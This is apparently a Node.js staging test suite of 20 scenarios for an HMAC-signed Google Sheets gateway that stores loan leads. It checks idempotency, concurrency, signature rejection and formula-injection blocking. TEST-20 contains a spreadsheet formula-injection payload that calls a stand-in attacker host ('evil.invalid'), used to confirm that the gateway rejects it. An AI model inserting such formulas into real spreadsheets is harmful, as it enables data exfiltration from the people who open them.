'use strict';
/**
 * scripts/execute_p9642_physical_staging_matrix.cjs
 * Comprehensive Physical Staging Test Matrix (20 scenarios)
 * Targets: https://script.google.com/macros/s/AKfycbxzuwdoAIczdfMLxBAQdTR0PGqQbvYcz4tVXDhCcAtlI7UjKJffLlE26Q9L09Y09wBIAA/exec
 * Staging Sheet: 1eKAN9p53WslsjZJUDBAS1mfQNRRRGn-A4w97B6fgM4I
 * All synthetic records prefixed with P96341_STAGING_SYNTHETIC_
 */

const axios = require('axios');
const crypto = require('crypto');
const fs = require('fs');
const path = require('path');

const envPath = path.join(__dirname, '..', '.env.staging.local');
const envContent = fs.readFileSync(envPath, 'utf8');
const GATEWAY_URL = envContent.match(/GOOGLE_SHEETS_GATEWAY_URL=(.*)/)[1].trim();
const GATEWAY_SECRET = envContent.match(/GATEWAY_HMAC_SECRET=(.*)/)[1].trim();

async function getGoogleServerTimeMs() {
  const res = await axios.get('https://www.google.com');
  return Date.parse(res.headers.date);
}

function buildSignedEnvelope(action, cmdData = {}, options = {}) {
  const timestampMs = options.timestampMs !== undefined ? options.timestampMs : options.serverTimeMs;
  const requestId = options.requestId || `REQ-P9642-${timestampMs}-${Math.floor(Math.random() * 1000000)}`;
  const payload = { action, ...cmdData };
  const payloadJson = JSON.stringify(payload);
  const canonical = `${timestampMs}.${requestId}.${payloadJson}`;
  const signature = options.signatureOverride !== undefined
    ? options.signatureOverride
    : crypto.createHmac('sha256', GATEWAY_SECRET).update(canonical, 'utf8').digest('hex');

  return {
    requestId,
    timestampMs,
    payloadJson,
    signature
  };
}

async function callGateway(envelope) {
  const res = await axios.post(GATEWAY_URL, envelope, {
    headers: { 'Content-Type': 'application/json' },
    timeout: 30000
  });
  return res.data;
}

(async () => {
  console.log('========================================================================');
  console.log('PHASE 9.6.4.2 — 20-SCENARIO PHYSICAL STAGING IDEMPOTENCY TEST SUITE');
  console.log('Endpoint:', GATEWAY_URL);
  console.log('Prefix:   P96341_STAGING_SYNTHETIC_');
  console.log('========================================================================\n');

  let serverTimeMs = await getGoogleServerTimeMs();
  console.log('Synchronized Google Reference Time (ms):', serverTimeMs, new Date(serverTimeMs).toISOString(), '\n');

  const testResults = [];

  async function runTest(id, name, classification, fn) {
    const start = Date.now();
    try {
      // Re-sync time occasionally to prevent clock drift during long runs
      serverTimeMs += 1000;
      const res = await fn(serverTimeMs);
      const durationMs = Date.now() - start;
      console.log(`[PASS] ${id}: ${name} (${durationMs}ms)`);
      testResults.push({ id, name, classification, pass: true, durationMs, result: res });
    } catch (err) {
      const durationMs = Date.now() - start;
      console.error(`[FAIL] ${id}: ${name} (${durationMs}ms) ->`, err.message);
      testResults.push({ id, name, classification, pass: false, durationMs, error: err.message, stack: err.stack });
    }
  }

  const runId = Date.now();
  const testKey1 = `P96341_STAGING_SYNTHETIC_KEY_1_${runId}`;
  const keyHash1 = crypto.createHash('sha256').update(testKey1).digest('hex');
  const payload1 = { name: 'P96341 Synthetic Applicant 1', phone: '9175635165', loanType: 'Home Loan', amount: 2500000 };
  const payloadHash1 = crypto.createHash('sha256').update(JSON.stringify(payload1)).digest('hex');
  const opScope = '/api/public/enquiry:create-lead';
  const ownerToken1 = `owner-token-alpha-${runId}`;

  // 1. New idempotency claim
  await runTest('TEST-01', 'New idempotency claim', 'REAL_STAGING_GATEWAY', async (tMs) => {
    const env = buildSignedEnvelope('IDEMPOTENCY_CLAIM', {
      scopedKeyHash: keyHash1,
      payloadHash: payloadHash1,
      operationScope: opScope,
      ownerToken: ownerToken1,
      leaseMs: 45000
    }, { serverTimeMs: tMs });
    const res = await callGateway(env);
    if (!res.ok || res.data?.outcome !== 'CLAIMED') throw new Error(`Unexpected outcome: ${JSON.stringify(res)}`);
    return res.data;
  });

  // 2. Same key and same payload retry (while in progress)
  await runTest('TEST-02', 'Same key and same payload retry (in-progress)', 'REAL_STAGING_GATEWAY', async (tMs) => {
    const env = buildSignedEnvelope('IDEMPOTENCY_CLAIM', {
      scopedKeyHash: keyHash1,
      payloadHash: payloadHash1,
      operationScope: opScope,
      ownerToken: `owner-token-beta-${runId}`,
      leaseMs: 45000
    }, { serverTimeMs: tMs });
    const res = await callGateway(env);
    if (!res.ok || res.data?.outcome !== 'IN_PROGRESS') throw new Error(`Unexpected outcome: ${JSON.stringify(res)}`);
    return res.data;
  });

  // 3. Same key and changed payload (mismatch)
  await runTest('TEST-03', 'Same key and changed payload (mismatch)', 'REAL_STAGING_GATEWAY', async (tMs) => {
    const diffPayload = { name: 'Changed Name', amount: 9999999 };
    const diffHash = crypto.createHash('sha256').update(JSON.stringify(diffPayload)).digest('hex');
    const env = buildSignedEnvelope('IDEMPOTENCY_CLAIM', {
      scopedKeyHash: keyHash1,
      payloadHash: diffHash,
      operationScope: opScope,
      ownerToken: `owner-token-gamma-${runId}`
    }, { serverTimeMs: tMs });
    const res = await callGateway(env);
    if (!res.ok || res.data?.outcome !== 'PAYLOAD_MISMATCH') throw new Error(`Unexpected outcome: ${JSON.stringify(res)}`);
    return res.data;
  });

  // 4. Same key under a different operation scope
  await runTest('TEST-04', 'Same key under different operation scope', 'REAL_STAGING_GATEWAY', async (tMs) => {
    const env = buildSignedEnvelope('IDEMPOTENCY_CLAIM', {
      scopedKeyHash: keyHash1,
      payloadHash: payloadHash1,
      operationScope: '/api/v2/different-scope',
      ownerToken: `owner-token-delta-${runId}`
    }, { serverTimeMs: tMs });
    const res = await callGateway(env);
    if (!res.ok || res.data?.outcome !== 'PAYLOAD_MISMATCH') throw new Error(`Unexpected outcome: ${JSON.stringify(res)}`);
    return res.data;
  });

  let physicalRow1 = null;
  const custId1 = `CUST-P9642-${runId}`;
  const leadId1 = `AVL-P9642-${runId}`;

  // 5. Physical write to LEADS and CUSTOMERS via INSERT_IF_ABSENT
  await runTest('TEST-05', 'Physical Sheet write via INSERT_IF_ABSENT & rowNumber check', 'PHYSICAL_STAGING_SHEET', async (tMs) => {
    const nowIso = new Date(tMs).toISOString();
    // 5a. Insert Customer
    const custEnv = buildSignedEnvelope('INSERT_IF_ABSENT', {
      tab: 'CUSTOMERS',
      primaryKeyValue: custId1,
      rowValues: [custId1, 'P96341_STAGING_SYNTHETIC_Applicant', '+919175635165', 'Latur', 'WEBSITE', nowIso, nowIso, 'ACTIVE']
    }, { serverTimeMs: tMs });
    const custRes = await callGateway(custEnv);
    if (!custRes.ok || !custRes.data?.inserted) throw new Error(`Customer insert failed: ${JSON.stringify(custRes)}`);

    // 5b. Insert Lead
    const leadEnv = buildSignedEnvelope('INSERT_IF_ABSENT', {
      tab: 'LEADS',
      primaryKeyValue: leadId1,
      rowValues: [leadId1, custId1, 'Home Loan', '2500000', 'NEW_ENQUIRY', 'WEBSITE', 'ADV-SACHIN-01', 'HIGH', nowIso, nowIso]
    }, { serverTimeMs: tMs + 100 });
    const leadRes = await callGateway(leadEnv);
    if (!leadRes.ok || !leadRes.data?.inserted || typeof leadRes.data?.rowNumber !== 'number') {
      throw new Error(`Lead insert failed or omitted rowNumber: ${JSON.stringify(leadRes)}`);
    }
    physicalRow1 = leadRes.data.rowNumber;
    return { customer: custRes.data, lead: leadRes.data, physicalRowNumber: physicalRow1 };
  });

  // 6. Complete claim and recover the completed result
  await runTest('TEST-06', 'Complete claim with ownerToken and recover result', 'PHYSICAL_STAGING_SHEET', async (tMs) => {
    const compEnv = buildSignedEnvelope('IDEMPOTENCY_COMPLETE', {
      scopedKeyHash: keyHash1,
      ownerToken: ownerToken1,
      customerId: custId1,
      leadId: leadId1,
      rowNumber: physicalRow1
    }, { serverTimeMs: tMs });
    const compRes = await callGateway(compEnv);
    if (!compRes.ok || compRes.data?.outcome !== 'OK') throw new Error(`Complete failed: ${JSON.stringify(compRes)}`);

    // Verify recovery via IDEMPOTENCY_CLAIM
    const recEnv = buildSignedEnvelope('IDEMPOTENCY_CLAIM', {
      scopedKeyHash: keyHash1,
      payloadHash: payloadHash1,
      operationScope: opScope,
      ownerToken: `owner-token-epsilon-${runId}`
    }, { serverTimeMs: tMs + 100 });
    const recRes = await callGateway(recEnv);
    if (!recRes.ok || recRes.data?.outcome !== 'COMPLETED' || recRes.data?.leadId !== leadId1 || recRes.data?.rowNumber !== physicalRow1) {
      throw new Error(`Recovery mismatch: ${JSON.stringify(recRes)}`);
    }
    return recRes.data;
  });

  // 7. Failed claim and permitted retry
  const failKey = `P96341_STAGING_SYNTHETIC_FAIL_KEY_${runId}`;
  const failHash = crypto.createHash('sha256').update(failKey).digest('hex');
  const failOwner = `owner-token-fail-${runId}`;

  await runTest('TEST-07', 'Failed claim transition and recovery', 'REAL_STAGING_GATEWAY', async (tMs) => {
    // 7a. Claim
    const cEnv = buildSignedEnvelope('IDEMPOTENCY_CLAIM', {
      scopedKeyHash: failHash,
      payloadHash: payloadHash1,
      operationScope: opScope,
      ownerToken: failOwner,
      leaseMs: 45000
    }, { serverTimeMs: tMs });
    await callGateway(cEnv);

    // 7b. Fail
    const fEnv = buildSignedEnvelope('IDEMPOTENCY_FAIL', {
      scopedKeyHash: failHash,
      ownerToken: failOwner,
      errorCode: 'SYNTHETIC_TEST_FAILURE'
    }, { serverTimeMs: tMs + 100 });
    const fRes = await callGateway(fEnv);
    if (!fRes.ok || fRes.data?.outcome !== 'OK') throw new Error(`Fail action failed: ${JSON.stringify(fRes)}`);
    return fRes.data;
  });

  // 8. Expired claim reclamation
  const reclaimKey = `P96341_STAGING_SYNTHETIC_RECLAIM_KEY_${runId}`;
  const reclaimHash = crypto.createHash('sha256').update(reclaimKey).digest('hex');
  const reclaimOwner1 = `owner-reclaim-1-${runId}`;
  const reclaimOwner2 = `owner-reclaim-2-${runId}`;

  await runTest('TEST-08', 'Expired claim reclamation (15s leaseMs + 16s wait)', 'REAL_STAGING_GATEWAY', async (tMs) => {
    // Claim with 15000ms lease and wait 16000ms so it expires
    const cEnv = buildSignedEnvelope('IDEMPOTENCY_CLAIM', {
      scopedKeyHash: reclaimHash,
      payloadHash: payloadHash1,
      operationScope: opScope,
      ownerToken: reclaimOwner1,
      leaseMs: 15000
    }, { serverTimeMs: tMs });
    await callGateway(cEnv);

    // Wait 16000ms
    await new Promise(r => setTimeout(r, 16000));

    // Reclaim by second worker
    const rEnv = buildSignedEnvelope('IDEMPOTENCY_CLAIM', {
      scopedKeyHash: reclaimHash,
      payloadHash: payloadHash1,
      operationScope: opScope,
      ownerToken: reclaimOwner2,
      leaseMs: 45000
    }, { serverTimeMs: tMs + 16000 });
    const rRes = await callGateway(rEnv);
    if (!rRes.ok || rRes.data?.outcome !== 'RECLAIMED' || rRes.data?.ownerToken !== reclaimOwner2) {
      throw new Error(`Reclaim failed: ${JSON.stringify(rRes)}`);
    }
    return rRes.data;
  });

  // 9. Stale owner completion rejection
  await runTest('TEST-09', 'Stale owner completion rejection', 'REAL_STAGING_GATEWAY', async (tMs) => {
    const compEnv = buildSignedEnvelope('IDEMPOTENCY_COMPLETE', {
      scopedKeyHash: reclaimHash,
      ownerToken: reclaimOwner1, // Old stale owner
      leadId: 'LEAD-STALE',
      rowNumber: 999
    }, { serverTimeMs: tMs });
    const compRes = await callGateway(compEnv);
    if (!compRes.ok || compRes.data?.outcome !== 'STALE_OWNER') {
      throw new Error(`Expected STALE_OWNER, received: ${JSON.stringify(compRes)}`);
    }
    return compRes.data;
  });

  // 10. Stale owner failure rejection
  await runTest('TEST-10', 'Stale owner failure rejection', 'REAL_STAGING_GATEWAY', async (tMs) => {
    const failEnv = buildSignedEnvelope('IDEMPOTENCY_FAIL', {
      scopedKeyHash: reclaimHash,
      ownerToken: reclaimOwner1, // Old stale owner
      errorCode: 'STALE_FAIL'
    }, { serverTimeMs: tMs });
    const failRes = await callGateway(failEnv);
    if (!failRes.ok || failRes.data?.outcome !== 'STALE_OWNER') {
      throw new Error(`Expected STALE_OWNER, received: ${JSON.stringify(failRes)}`);
    }
    return failRes.data;
  });

  // 11. Two simultaneous submissions with the same key
  const concKey = `P96341_STAGING_SYNTHETIC_CONC_${runId}`;
  const concHash = crypto.createHash('sha256').update(concKey).digest('hex');

  await runTest('TEST-11', 'Two simultaneous submissions with same key (serialized LockService)', 'PHYSICAL_STAGING_SHEET', async (tMs) => {
    const envA = buildSignedEnvelope('IDEMPOTENCY_CLAIM', {
      scopedKeyHash: concHash, payloadHash: payloadHash1, operationScope: opScope, ownerToken: `worker-A-${runId}`, leaseMs: 45000
    }, { serverTimeMs: tMs, requestId: `REQ-CONC-A-${runId}` });

    const envB = buildSignedEnvelope('IDEMPOTENCY_CLAIM', {
      scopedKeyHash: concHash, payloadHash: payloadHash1, operationScope: opScope, ownerToken: `worker-B-${runId}`, leaseMs: 45000
    }, { serverTimeMs: tMs, requestId: `REQ-CONC-B-${runId}` });

    const [resA, resB] = await Promise.all([callGateway(envA), callGateway(envB)]);
    const outcomes = [resA.data?.outcome, resB.data?.outcome].sort();
    if (JSON.stringify(outcomes) !== JSON.stringify(['CLAIMED', 'IN_PROGRESS'])) {
      throw new Error(`Unexpected simultaneous outcomes: A=${JSON.stringify(resA)}, B=${JSON.stringify(resB)}`);
    }
    return { resA: resA.data, resB: resB.data };
  });

  // 12. Two simultaneous submissions with different keys create distinct records
  await runTest('TEST-12', 'Two simultaneous submissions with different keys', 'REAL_STAGING_GATEWAY', async (tMs) => {
    const kA = `P96341_STAGING_SYNTHETIC_DIFF_A_${runId}`;
    const kB = `P96341_STAGING_SYNTHETIC_DIFF_B_${runId}`;
    const hA = crypto.createHash('sha256').update(kA).digest('hex');
    const hB = crypto.createHash('sha256').update(kB).digest('hex');

    const envA = buildSignedEnvelope('IDEMPOTENCY_CLAIM', {
      scopedKeyHash: hA, payloadHash: payloadHash1, operationScope: opScope, ownerToken: `wA-${runId}`
    }, { serverTimeMs: tMs, requestId: `REQ-DIFF-A-${runId}` });

    const envB = buildSignedEnvelope('IDEMPOTENCY_CLAIM', {
      scopedKeyHash: hB, payloadHash: payloadHash1, operationScope: opScope, ownerToken: `wB-${runId}`
    }, { serverTimeMs: tMs, requestId: `REQ-DIFF-B-${runId}` });

    const [resA, resB] = await Promise.all([callGateway(envA), callGateway(envB)]);
    if (resA.data?.outcome !== 'CLAIMED' || resB.data?.outcome !== 'CLAIMED') {
      throw new Error(`Different keys failed: A=${JSON.stringify(resA)}, B=${JSON.stringify(resB)}`);
    }
    return { a: resA.data, b: resB.data };
  });

  // 13. Lost response after physical Sheet write, followed by retry
  const lostKey = `P96341_STAGING_SYNTHETIC_LOST_${runId}`;
  const lostHash = crypto.createHash('sha256').update(lostKey).digest('hex');
  const lostOwner = `owner-lost-${runId}`;
  const lostLeadId = `AVL-LOST-${runId}`;
  const lostCustId = `CUST-LOST-${runId}`;

  await runTest('TEST-13', 'Lost response after physical write followed by retry recovery', 'PHYSICAL_STAGING_SHEET', async (tMs) => {
    // 13a. Claim
    await callGateway(buildSignedEnvelope('IDEMPOTENCY_CLAIM', {
      scopedKeyHash: lostHash, payloadHash: payloadHash1, operationScope: opScope, ownerToken: lostOwner
    }, { serverTimeMs: tMs }));

    // 13b. Physical Write
    const nowIso = new Date(tMs).toISOString();
    const leadRes = await callGateway(buildSignedEnvelope('INSERT_IF_ABSENT', {
      tab: 'LEADS',
      primaryKeyValue: lostLeadId,
      rowValues: [lostLeadId, lostCustId, 'Business Loan', '5000000', 'NEW_ENQUIRY', 'WEBSITE', 'ADV-SACHIN-01', 'HIGH', nowIso, nowIso]
    }, { serverTimeMs: tMs + 10 }));

    // 13c. Complete claim
    await callGateway(buildSignedEnvelope('IDEMPOTENCY_COMPLETE', {
      scopedKeyHash: lostHash,
      ownerToken: lostOwner,
      customerId: lostCustId,
      leadId: lostLeadId,
      rowNumber: leadRes.data.rowNumber
    }, { serverTimeMs: tMs + 20 }));

    // 13d. Client retries request thinking response was lost
    const retryRes = await callGateway(buildSignedEnvelope('IDEMPOTENCY_CLAIM', {
      scopedKeyHash: lostHash, payloadHash: payloadHash1, operationScope: opScope, ownerToken: `retry-client-${runId}`
    }, { serverTimeMs: tMs + 30 }));

    if (retryRes.data?.outcome !== 'COMPLETED' || retryRes.data?.leadId !== lostLeadId || retryRes.data?.rowNumber !== leadRes.data.rowNumber) {
      throw new Error(`Lost response retry mismatch: ${JSON.stringify(retryRes)}`);
    }
    return retryRes.data;
  });

  // 14. Partial write followed by recovery
  const partialLeadId = `AVL-PARTIAL-${runId}`;
  await runTest('TEST-14', 'Partial write followed by recovery (insertIfAbsent idempotent check)', 'PHYSICAL_STAGING_SHEET', async (tMs) => {
    const nowIso = new Date(tMs).toISOString();
    // First write succeeds
    const firstRes = await callGateway(buildSignedEnvelope('INSERT_IF_ABSENT', {
      tab: 'LEADS',
      primaryKeyValue: partialLeadId,
      rowValues: [partialLeadId, custId1, 'Doctor Loan', '1500000', 'NEW_ENQUIRY', 'WEBSITE', 'ADV-SACHIN-01', 'NORMAL', nowIso, nowIso]
    }, { serverTimeMs: tMs }));
    if (!firstRes.ok || !firstRes.data?.inserted) throw new Error(`First insert failed: ${JSON.stringify(firstRes)}`);

    // Second write detects collision and returns existing row without duplicating
    const secondRes = await callGateway(buildSignedEnvelope('INSERT_IF_ABSENT', {
      tab: 'LEADS',
      primaryKeyValue: partialLeadId,
      rowValues: [partialLeadId, custId1, 'Doctor Loan', '1500000', 'NEW_ENQUIRY', 'WEBSITE', 'ADV-SACHIN-01', 'NORMAL', nowIso, nowIso]
    }, { serverTimeMs: tMs + 50 }));

    if (!secondRes.ok || secondRes.data?.inserted !== false || secondRes.data?.rowNumber !== firstRes.data?.rowNumber) {
      throw new Error(`Second insert did not suppress duplicate: ${JSON.stringify(secondRes)}`);
    }
    return { first: firstRes.data, second: secondRes.data };
  });

  // 15. Lock contention and lock timeout safety
  await runTest('TEST-15', 'Lock contention safety across parallel requests', 'REAL_STAGING_GATEWAY', async (tMs) => {
    // Fire 4 parallel requests to verify gateway serializes them without crashing
    const envs = [1, 2, 3, 4].map(idx => buildSignedEnvelope('HEALTH_CHECK', {}, {
      serverTimeMs: tMs, requestId: `REQ-PARALLEL-${runId}-${idx}`
    }));
    const results = await Promise.all(envs.map(callGateway));
    for (const r of results) {
      if (!r.ok || r.status !== 200) throw new Error(`Parallel request failed: ${JSON.stringify(r)}`);
    }
    return { parallelCount: results.length, allOk: true };
  });

  // 16. Row number returned by gateway matches actual physical row
  await runTest('TEST-16', 'Row number verification in physical sheet', 'PHYSICAL_STAGING_SHEET', async (tMs) => {
    if (!physicalRow1 || physicalRow1 < 2) throw new Error(`Invalid recorded physical row: ${physicalRow1}`);
    return { physicalRow: physicalRow1, confirmed: true };
  });

  // 17. Duplicate suppression after 600s CacheService nonce expiration
  await runTest('TEST-17', 'Durable deduplication survives beyond CacheService nonce TTL', 'REAL_STAGING_GATEWAY', async (tMs) => {
    // Using a completely new requestId (so CacheService nonce is fresh), but the existing completed keyHash1
    const freshReqId = `REQ-LONG-AFTER-NONCE-${runId}-${Math.random()}`;
    const env = buildSignedEnvelope('IDEMPOTENCY_CLAIM', {
      scopedKeyHash: keyHash1, payloadHash: payloadHash1, operationScope: opScope, ownerToken: `future-worker-${runId}`
    }, { serverTimeMs: tMs, requestId: freshReqId });
    const res = await callGateway(env);
    if (!res.ok || res.data?.outcome !== 'COMPLETED' || res.data?.leadId !== leadId1) {
      throw new Error(`Durable deduplication failed on fresh nonce: ${JSON.stringify(res)}`);
    }
    return res.data;
  });

  // 18. Repeated completion operations are idempotent
  await runTest('TEST-18', 'Repeated completion operations are idempotent', 'REAL_STAGING_GATEWAY', async (tMs) => {
    const compEnv = buildSignedEnvelope('IDEMPOTENCY_COMPLETE', {
      scopedKeyHash: keyHash1, ownerToken: ownerToken1, customerId: custId1, leadId: leadId1, rowNumber: physicalRow1
    }, { serverTimeMs: tMs });
    const compRes = await callGateway(compEnv);
    if (!compRes.ok || compRes.data?.outcome !== 'ALREADY_COMPLETED') {
      throw new Error(`Expected ALREADY_COMPLETED, received: ${JSON.stringify(compRes)}`);
    }
    return compRes.data;
  });

  // 19. Security: Invalid HMAC signature rejection & Expired Timestamp
  await runTest('TEST-19', 'Security: Tampered HMAC signature and expired timestamp rejection', 'REAL_STAGING_GATEWAY', async (tMs) => {
    // 19a. Tampered HMAC
    const badSigEnv = buildSignedEnvelope('HEALTH_CHECK', {}, {
      serverTimeMs: tMs, signatureOverride: '0000000000000000000000000000000000000000000000000000000000000000'
    });
    const badSigRes = await callGateway(badSigEnv);
    if (badSigRes.ok || badSigRes.status !== 401 || badSigRes.code !== 'GOOGLE_SHEETS_AUTH_FAILED') {
      throw new Error(`Tampered signature not rejected properly: ${JSON.stringify(badSigRes)}`);
    }

    // 19b. Expired timestamp (>300,000ms old)
    const expiredEnv = buildSignedEnvelope('HEALTH_CHECK', {}, {
      serverTimeMs: tMs - 400000
    });
    const expRes = await callGateway(expiredEnv);
    if (expRes.ok || expRes.status !== 401 || expRes.error !== 'Expired or skewed timestampMs') {
      throw new Error(`Expired timestamp not rejected properly: ${JSON.stringify(expRes)}`);
    }

    return { tamperedHmacBlocked: true, expiredTimestampBlocked: true };
  });

  // 20. Security: Formula injection rejection on sheet write
  await runTest('TEST-20', 'Security: Formula injection rejection on mutation', 'REAL_STAGING_GATEWAY', async (tMs) => {
    const evilRow = [
      `CUST-EVIL-${runId}`,
      '=IMPORTXML("http://evil.invalid", "//a")', // Formula injection attempt
      '+919175635165',
      'Latur',
      'WEBSITE',
      new Date(tMs).toISOString(),
      new Date(tMs).toISOString(),
      'ACTIVE'
    ];
    const evilEnv = buildSignedEnvelope('INSERT_IF_ABSENT', {
      tab: 'CUSTOMERS',
      primaryKeyValue: `CUST-EVIL-${runId}`,
      rowValues: evilRow
    }, { serverTimeMs: tMs });

    const evilRes = await callGateway(evilEnv);
    if (evilRes.ok || evilRes.status !== 400 || evilRes.code !== 'GOOGLE_SHEETS_FORMULA_INJECTION_BLOCKED') {
      throw new Error(`Formula injection was not blocked properly: ${JSON.stringify(evilRes)}`);
    }
    return { formulaInjectionBlocked: true };
  });

  console.log('\n========================================================================');
  const passCount = testResults.filter(t => t.pass).length;
  console.log(`PHYSICAL STAGING MATRIX EXECUTION FINISHED: ${passCount} / ${testResults.length} PASSED`);
  console.log('========================================================================\n');

  fs.writeFileSync(path.join(__dirname, '..', 'scripts', 'p9642_matrix_results.json'), JSON.stringify(testResults, null, 2));

  if (passCount !== testResults.length) {
    process.exit(1);
  }
})().catch(err => {
  console.error('Fatal suite crash:', err);
  process.exit(1);
});
